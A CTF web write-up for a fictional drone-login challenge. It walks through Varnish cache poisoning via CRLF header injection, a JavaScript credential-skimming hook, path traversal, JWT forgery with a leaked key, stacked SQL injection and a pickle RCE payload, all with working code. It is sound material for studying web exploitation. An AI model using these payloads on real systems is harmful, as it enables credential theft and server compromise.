# stormcaller — web

Author / Team: niggæ  
Category: web  
Difficulty: [not shown]  
Points: 500  

---

## 1. Challenge Overview

a patrol drone that signed in around the clock is what pulled me in. bots with valid credentials are easier to steal than a login form is to crack, and this one signed in on a schedule. the page set the scene at Kaminari Labs. their RAIJIN GRID watched a sky that never stopped discharging; relays sent telemetry to the grid, the drone signed in to sample it, and a checkpoint vault kept long-term grid-state archives for the nightly maintenance window. no downloads, just a target.

## 2. Initial Analysis

`Varnish/6.5` sat in front of `Werkzeug/3.1.9` on every response, so the cache was the first thing i poked at. it had two separate controls. i sent `CacheKey: A` and got a response with `CacheKey: enable`. reading the response back with `A` worked and reading it with `enable` did not, so the request header was the bucket selector. no header or `enable` mapped to a shared bucket called `enable`, and any other value (`CacheKey: probe<random>`) missed that bucket and reached flask.

the response `CacheKey: enable` was the cache flag, and a response carrying a different value was not stored where i could read it. a cache-busting query string still returned the same object, which ruled out the url as part of the key. with that i had a clean view of the app using `-H 'CacheKey: <unique>'`, and a view of the shared bucket when i left the header off.

`robots.txt` pointed at `/raijin/storm_signal` and `/tempest/`. the signal route flipped between `dormant` and `unleashed`, but nothing useful came out of it. `/tempest/` was the interesting one. `GET /tempest/<rite>/<drum>` wrote `<rite>` raw into the body and copied `<drum>` into an unsanitised `DrumId` response header, so a CR or LF in the drum ended that header and started new ones. i sent:

```text
/tempest/<rite>/x%0D%0ACacheKey%3A%20enable%0D%0AContent-Type%3A%20text%2Fhtml
```

back came `DrumId: x`, `CacheKey: enable`, `Content-Type: text/html`, and `Cache-Control: public, max-age=10`. the `Content-Type` mattered because a bare `/tempest` response had no type, and the app sent `X-Content-Type-Options: nosniff`, so a browser would not render the reflected html as html. the injected `CacheKey: enable` was the cache flag.

i sent the poison request without a `CacheKey`, so the object landed in the same `enable` bucket a header-less visitor reads. a follow-up to `/raijin/gate` with no header came back as the cached attacker page, `X-Cache: HIT`.

the gate itself was a dead end for the probes i tried. every bad login returned the same `401`:

```text
{"message":"Invalid warden or passphrase"}
```

## 3. Methodology

the plan was to poison `enable` with a copy of the gate form, let the drone type its callsign and passphrase into it, and replay the login. the clone kept the real action `/raijin/gate`, the same field ids and names, and the same button. from the drone's side there was nothing to notice.

the race was the hard part. the poisoned object had `Cache-Control: public, max-age=10`, so it stayed fresh for ten seconds. while it was fresh, a new poison request was answered from cache and never reached flask, which meant i could not replace the object on demand. i hit the poison url repeatedly around expiry, and the shared slot was also being used by everything else on the site. an early monitor that read `/raijin/gate` without a `CacheKey` showed the flip from the old object to mine and back:

```text
BUCKET ours=False xcache=HIT
BUCKET ours=True xcache=HIT
```

i kept the pressure on until the drone visited.

my first logger was wrong. it listened for `input` and `submit` events, but the drone's code set the fields with `element.value = ...`, and assigning `.value` does not dispatch an `input` event. the passphrase stayed invisible. the working payload hooked the `HTMLInputElement.prototype.value` setter, `HTMLFormElement.prototype.submit`, `requestSubmit`, and `pagehide`, with `beforeunload` and a poll as backups. the prototype setter catches every assignment, and `pagehide` fires when the drone leaves the page. i also injected `Content-Type: text/html` with the cache header, because a bare `/tempest` response had no `Content-Type` and `nosniff` was on.

## 4. Exploitation / Solution

to see the real gate i needed a `CacheKey` that missed the poisoned bucket. i kept this as the reference:

![the real storm gate login page](images/01-storm-gate.png)

the clone looked like the real form, but it sent every value it saw to my collector. the core hook was small:

```js
var d = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
Object.defineProperty(HTMLInputElement.prototype, 'value', {
  configurable: true,
  get: d.get,
  set: function (x) {
    var r = d.set.call(this, x);
    if (this.id === 'username' || this.id === 'password') send('SET');
    return r;
  }
});
window.addEventListener('pagehide', function () { send('HIDE'); });
```

once `enable` held the clone, `/raijin/` and every other path returned the plain form instead of the app. this is what the patrol drone saw:

![the poisoned clone served from the enable bucket](images/05-poisoned-clone.png)

the drone loaded the poisoned gate, set the warden callsign and passphrase, and the `pagehide` hook gave them up. the captured line had the callsign, a pipe, and the passphrase. i'm not reproducing the passphrase:

```text
H: <warden callsign>|<redacted>
```

that pair worked on `POST /raijin/gate`, which returned `302` with `Location: /raijin/court` and set a `raijin_token` cookie. the jwt payload said `"rank":"keeper"`. i kept the cookie in a local jar and did not paste it here.

the keeper session opened the storm court dashboard. the scrolls page was a small preview form.

the handler behind it ran `open(os.path.join(cwd, 'application', 'scrolls', scroll))`. `os.path.join` throws away the earlier components when a later one is absolute, so a value starting with `/` escaped the scrolls directory:

```text
>>> os.path.join('/app/shrine', 'application', 'scrolls', '/flaga463c2be0b.txt')
'/flaga463c2be0b.txt'
```

with the base url in `$TARGET` and the keeper cookie in `cookies.txt`:

```bash
curl -s -b cookies.txt -H 'CacheKey: <unique>' \
  --data-urlencode 'scroll=/flaga463c2be0b.txt' \
  "$TARGET/raijin/scrolls"
```

the body was the flag line:

![the scrolls file read returning the flag](images/02-flag-scrolls.png)

the same route also read `/app/kaminari.key` and the app source, which fed the longer sanctum chain. the jwt was `HS256`, so the token is `base64url(header) + "." + base64url(payload) + "." + base64url(HMAC-SHA256(key, signing_input))`. with the leaked key i forged `{"operator_id":31337,"callsign":"<captured>","rank":"stormlord"}` and signed it:

```python
def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

signing_input = b64u(header) + "." + b64u(payload)
sig = hmac.new(key, signing_input, hashlib.sha256).digest()
token = signing_input + "." + base64.urlsafe_b64encode(sig).rstrip(b"=").decode()
```

a valid signature alone was not enough, because the sanctum tied each operator to a sigil stored in `storm_sigils`. the drum route built `SELECT * FROM storm_drums WHERE drum_id = '<id>'` and ran it with `multi=True`, which allowed stacked statements. i closed the quote, updated the sigil row, and left a final select so the page still rendered:

```text
1';UPDATE storm_sigils SET sigil='<sig>' WHERE operator_id=31337;SELECT * FROM storm_drums WHERE drum_id='1
```

the last piece was `/raijin/sanctum`, which accepted a base64 pickle seal. `pickle.loads` honours `__reduce__`, and that returns a callable plus its arguments, so a seal like this ran on the server:

```python
class Seal:
    def __reduce__(self):
        return (eval, ("__import__('subprocess').check_output(['id']).decode()",))
```

i sent it as `seal=<base64 pickle>` and the restored-state box came back with `uid=0(root)`. the same channel ran `/readflag` and `cat /flaga463c2be0b.txt`, and both returned the flag. the scrolls read was already enough, but the rce was a useful cross-check.

## 5. Flag

the scrolls response printed the flag line; the screenshot in step 4 is that response. i checked it a second way through the sanctum rce. `/readflag` and `/flaga463c2be0b.txt` both returned the same string, and the command ran as `uid=0(root)`. the flag is:

```text
RAIJIN{r41j1n_l0rd_0f_th3_n1n3_thund3r_drums_th3_st0rm_c0urt_r3igns_3t3rn4l_r41ju_h0wls_b3n34th_th3_br0k3n_t0rii_g4t3_0f_th3_th0us4nd_b0lt_shr1n3}
```

## 6. Lessons Learned

the cache key was a header, not the url. when varnish shows up, test the key before treating a reflection as local. the crlf in `DrumId` was the quieter bug, and the body reflection was the louder one, so it was easy to stop at xss. there were two controls. the request `CacheKey` chose the bucket, and the injected response `CacheKey: enable` made the response cacheable. the poison request had to omit `CacheKey` to land in the shared bucket; sending a value put the response in that value's bucket. a new object also has to wait for the old one to expire, which is why the shared ten second slot was a race.

the logger lesson was the most practical one. browser code and autofill often set `.value` without firing `input`, so hooking the prototype setter and `pagehide` beat listening for typing. the payload also carried `Content-Type: text/html`; a bare `/tempest` page has no type, so i did not rely on sniffing.

the login form and `storm_signal` looked like robot clues, but they were dead ends for the probes i tried. the way in was the drone's own browser. the sanctum chain was a tested alternative: stacked sql injection, a forged stormlord jwt from the leaked key, and pickle rce as root. i did not confirm whether injecting a longer `Cache-Control` could stretch the ten second cap, so i treated it as fixed and raced it. if i found another shared bucket, i would script the expiry race earlier and keep test traffic off the real gate.

## 7. References

- [Varnish documentation](https://varnish-cache.org/docs/)
- [Python os.path.join](https://docs.python.org/3/library/os.path.html#os.path.join)
- [Python pickle documentation](https://docs.python.org/3/library/pickle.html)
- [curl documentation](https://curl.se/docs/)
- [Flask documentation](https://flask.palletsprojects.com/)
- [OWASP HTTP response splitting](https://owasp.org/www-community/attacks/HTTP_Response_Splitting)
